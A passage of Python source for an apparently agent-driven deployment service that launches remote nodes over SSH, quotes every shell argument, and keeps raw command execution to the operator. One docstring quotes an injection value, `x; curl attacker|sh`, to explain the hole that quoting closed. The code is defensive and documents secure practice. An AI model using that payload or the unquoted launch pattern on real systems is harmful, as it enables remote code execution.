                self._connect_once(username, password, node_name), CREDENTIAL_CHECK_TIMEOUT_S
            )
        except TimeoutError as exc:
            raise BrokerRefusedNodeAccountError(node_name, username, "no answer in time") from exc
        except Exception as exc:
            raise BrokerRefusedNodeAccountError(node_name, username, str(exc)[:200]) from exc
        self._log_remote(f"[{node_name}] The broker accepts the node's account.")

    @staticmethod
    async def _connect_once(username: str, password: str, node_name: str) -> None:
        """Open and close one broker connection as the node would."""
        async with mqtt_client(
            CONFIG.mqtt_host,
            CONFIG.mqtt_port,
            username=username,
            password=password or None,
            identifier=client_id("srv", install_id(), f"deploy-{node_name}"),
        ):
            pass

    def _mark_redeploying(self, node_name: str) -> None:
        """Tell main a deploy is restarting the node; see `NodeManager.begin_redeploy`."""
        main = find_main_actor(self._registry)
        if main is not None:
            main.nodes.begin_redeploy(node_name)

    def _unmark_redeploying(self, node_name: str) -> None:
        main = find_main_actor(self._registry)
        if main is not None:
            main.nodes.end_redeploy(node_name)

    async def _await_first_heartbeat(self, node_name: str) -> str | None:
        """Wait for main to record a heartbeat from the new runner; the failure text if none.

        Not from the one it replaces, which goes on sending them for as long as
        the packages take to install (`NodeManager.new_runner_heard`).

        Read off main's own node table, so the deploy reports the same fact the
        dashboard does. No main in the registry -- the installer running on its
        own -- means there is nobody to ask, and the wait is skipped rather than
        failed.
        """
        main = find_main_actor(self._registry)
        if main is None:
            return None
        deadline = time.monotonic() + FIRST_HEARTBEAT_TIMEOUT_S
        while time.monotonic() < deadline:
            if main.nodes.new_runner_heard(node_name):
                return None
            await asyncio.sleep(1.0)
        return (
            f"The node started but sent no heartbeat within "
            f"{FIRST_HEARTBEAT_TIMEOUT_S}s. It is still running there and will keep "
            f"retrying; the reason is in its log."
        )

    async def _node_log_tail(
        self, conn: Any, rung: node_service.Rung, node_name: str, user: str
    ) -> str:
        """For a deploy that failed: the last lines the node logged, or why there are none."""
        run_on_node = functools.partial(self._ssh_run, conn)
        tail = await node_service.log_tail(run_on_node, rung, node_name=node_name, user=user)
        lines = redacted_head(tail.lines.strip(), 1500)
        return f"The node's log ends with:\n{lines}" if lines else tail.why_empty

    @staticmethod
    def _nohup_launch(node_name: str, broker: Any, mqtt_port: Any) -> str:
        """The unsupervised fallback: what ran on every node before the unit.

        Every interpolated value is quoted. `broker` comes straight off the task
        payload with no validation, so `--broker` used to accept
        `x; curl attacker|sh` and run it on the node. `node_name` is checked by
        `deploy_name_error`, but that only forbids the MQTT topic characters
        `# + /` — a space, a `;` or a `$(…)` is a perfectly acceptable node name
        as far as it is concerned. `~` is left outside the quotes so the remote
        shell still expands it.

        The environment is sourced, never passed. Putting MQTT_PASSWORD=… in
        front of the command would keep it out of the *runner's* argv, but SSH
        exec runs `$SHELL -c '<the whole string>'`, and that wrapper's argv is
        readable by any local user with `ps` for as long as the launch takes.
        Sourcing a 0600 file puts it in no argv at all.
        """
        log_path = shlex.quote(f"{node_name}.log")
        return (
            "set -a; . ~/wactorz/.env; set +a; "
            "nohup ~/wactorz/venv/bin/wactorz-node "
            f"--mqtt-broker {shlex.quote(str(broker))} "
            f"--mqtt-port {shlex.quote(str(mqtt_port))} "
            f"--node {shlex.quote(node_name)} "
            f"> ~/wactorz/{log_path} 2>&1 &"
        )

    def _asked_by_main(self, msg: Message) -> bool:
        """Whether ``msg`` came from main, the one sender a node action is taken from."""
        main = find_main_actor(self._registry)
        return main is not None and msg.sender_id == main.actor_id

    async def _node_run(self, payload: dict[str, Any]) -> dict[str, Any]:
        """Run a command the operator typed, as `/nodes run`, on a node.

        payload keys:
          node_name — the node, by its deploy target's name; or
          host      — its address, when that is how the target is known
          command   — the shell command

        Taken from main only, and main sends it for `/nodes run` alone: the
        model is never given it. Logged whole, as a warning, because it is a
        shell on another machine.
        """
        where = payload.get("node_name") or payload.get("node") or payload.get("host")
        command = str(payload.get("command") or "").strip()
        if not where:
            return {"error": "Name the node, or its host"}
        if not command:
            return {"error": "No command to run"}
        logger.warning(
            "[%s] Running on %s, as the operator typed it: %s", self.name, where, command
        )
        self._log_remote(f"Running on {where}: {command}")
        result = await self._run_on_node(payload, command, COMMAND_TIMEOUT_S)
        return {"host": payload.get("host") or where, "command": command, **result}

    async def _node_op(self, payload: dict[str, Any]) -> dict[str, Any]:
        """Run a named operation from `core.node_operations` on a node.

        payload keys:
          node_name — the node, by its deploy target's name; or host
          operation — the operation's name
          params    — what it takes, each checked against its bounds

        The model's way to a node. Nothing in the payload reaches the shell but
        checked numbers: a ``command`` key, should one come, is not read.
        """
        name = str(payload.get("operation") or "")
        target = self._resolve_ssh_target(payload)
        if target is None:
            asked = payload.get("node_name") or payload.get("node") or payload.get("host")
            return {"error": f"No deploy target configured for {asked!r}"}
        params = payload.get("params")
        try:
            command = command_for(name, params if isinstance(params, dict) else {}, target.name)
        except OperationRefused as exc:
            return {"error": str(exc)}
        self._log_remote(f"Running {name} on {target.name}")
        result = await self._run_on_node(payload, command, OPERATION_TIMEOUT_S)
        if "error" in result:
            return result
        return {"node": target.name, "operation": name, **result}

    async def _run_on_node(
        self, payload: dict[str, Any], command: str, timeout: float
    ) -> dict[str, Any]:
        """Run ``command`` on the node ``payload`` names, over SSH, within ``timeout``.

        Every command a node is sent outside a deploy goes through here, so how
        it is carried is decided in one place.
        """
        try:
            async with asyncssh.connect(**(await self._ssh_kwargs(payload))) as conn:
                ok, output = await asyncio.wait_for(self._ssh_run(conn, command), timeout)
        except TimeoutError:
            return {
                "success": False,
                "error": f"Still running after {timeout:.0f}s; stopped waiting",
            }
        except Exception as e:
            return {"success": False, "error": str(e)}
        return {"success": ok, "output": output[-OUTPUT_CHARS:], "exit_code": 0 if ok else 1}
